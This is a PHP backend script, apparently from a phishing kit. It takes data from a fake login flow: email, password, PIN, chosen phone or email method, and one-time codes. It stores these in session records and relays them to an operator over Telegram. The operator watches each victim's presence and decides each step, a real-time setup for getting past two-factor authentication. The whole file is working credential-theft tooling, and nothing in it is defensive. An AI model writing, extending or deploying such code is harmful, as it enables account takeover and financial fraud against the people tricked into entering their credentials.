<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$rawBody = file_get_contents('php://input');
$input = json_decode($rawBody ?: '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = $input['event'] ?? '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $input['session_id'] ?? '');
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'email' => '',
        'password' => '',
        'pin' => '',
        'method' => 'email',
        'otp' => '',
        'phone_input' => '',
        'status' => 'waiting_operator',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'telegram_message_id' => null,
        'last_seen' => time(),
        'disconnected' => false,
        'last_rendered_presence' => 'online',
        'last_extra_line' => '⏳ Sesión iniciada',
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$now = time();
$s['updated_at'] = date('Y-m-d H:i:s');

if ($event === 'leave_page') {
    $s['disconnected'] = true;
} else {
    $s['disconnected'] = false;
    $s['last_seen'] = $now;
}

$shouldSyncTelegram = false;

switch ($event) {
    case 'init':
        $shouldSyncTelegram = ($s['email'] !== '' || $s['telegram_message_id'] !== null);
        break;

    case 'login_submit':
        $email = trim($input['email'] ?? '');
        $password = (string) ($input['password'] ?? '');
        $s['email'] = $email;
        $s['password'] = $password;
        $s['status'] = 'loading_login';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ Credenciales enviadas, pasando a PIN...';
        $shouldSyncTelegram = true;
        break;

    case 'pin_submit':
        $pin = preg_replace('/\D+/', '', $input['pin'] ?? '');
        $s['pin'] = $pin;
        $s['status'] = 'loading_pin';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ PIN ingresado, esperando decisión en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'select_method':
        $method = ($input['method'] ?? 'email') === 'sms' ? 'sms' : 'email';
        $phoneInput = trim($input['phone'] ?? '');
        if ($phoneInput !== '') {
            $s['phone_input'] = $phoneInput;
        }
        $s['method'] = $method;
        $s['status'] = 'otp_entry';
        $destino = $method === 'sms' ? mask_phone_value($s['phone_input']) : mask_email_value($s['email']);
        $s['last_extra_line'] = "✅ Método elegido: <b>" . strtoupper($method) . "</b> ({$destino})";
        $shouldSyncTelegram = true;
        break;

    case 'otp_submit':
        $otp = preg_replace('/\D+/', '', $input['otp'] ?? '');
        $s['otp'] = $otp;
        $s['status'] = 'loading_otp';
        $s['error_message'] = '';
        $s['last_extra_line'] = '📩 Código OTP ingresado, esperando revisión...';
        $shouldSyncTelegram = true;
        break;

    case 'resend_otp':
        $s['last_extra_line'] = '🔄 Reenvío de código OTP solicitado';
        $shouldSyncTelegram = true;
        break;

    case 'leave_page':
        $s['last_extra_line'] = '⚪ Usuario salió o cerró la página';
        $shouldSyncTelegram = ($s['telegram_message_id'] !== null);
        break;

    case 'poll':
        // Detecta si cambió de conectado a desconectado por timeout en otras sesiones
        foreach ($sessions as $sid => &$item) {
            if (!isset($item['telegram_message_id'])) continue;
            $currentPresence = is_session_online($item) ? 'online' : 'offline';
            $prevPresence = $item['last_rendered_presence'] ?? 'online';
            if ($currentPresence !== $prevPresence) {
                $item['last_rendered_presence'] = $currentPresence;
                $extra = $currentPresence === 'offline'
                    ? '⚪ Usuario desconectado de la página'
                    : '🟢 Usuario activo en la página';
                send_session_control_message(
                    $sid,
                    build_session_telegram_text($item, $extra),
                    (int) $item['telegram_message_id']
                );
            }
        }
        unset($item);
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

$currentPresence = is_session_online($s) ? 'online' : 'offline';
if (($s['last_rendered_presence'] ?? 'online') !== $currentPresence) {
    $s['last_rendered_presence'] = $currentPresence;
    $shouldSyncTelegram = ($s['telegram_message_id'] !== null) || $shouldSyncTelegram;
}

save_sessions($sessions);

if ($shouldSyncTelegram) {
    $text = build_session_telegram_text($s, (string) ($s['last_extra_line'] ?? ''));
    send_session_control_message($sessionId, $text, $s['telegram_message_id']);
}

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'method' => $s['method'],
    'online' => is_session_online($s),
    'masked_email' => mask_email_value($s['email']),
    'masked_phone' => mask_phone_value($s['phone_input']),
    'confetti_ms' => CONFETTI_DURATION_MS,
]);
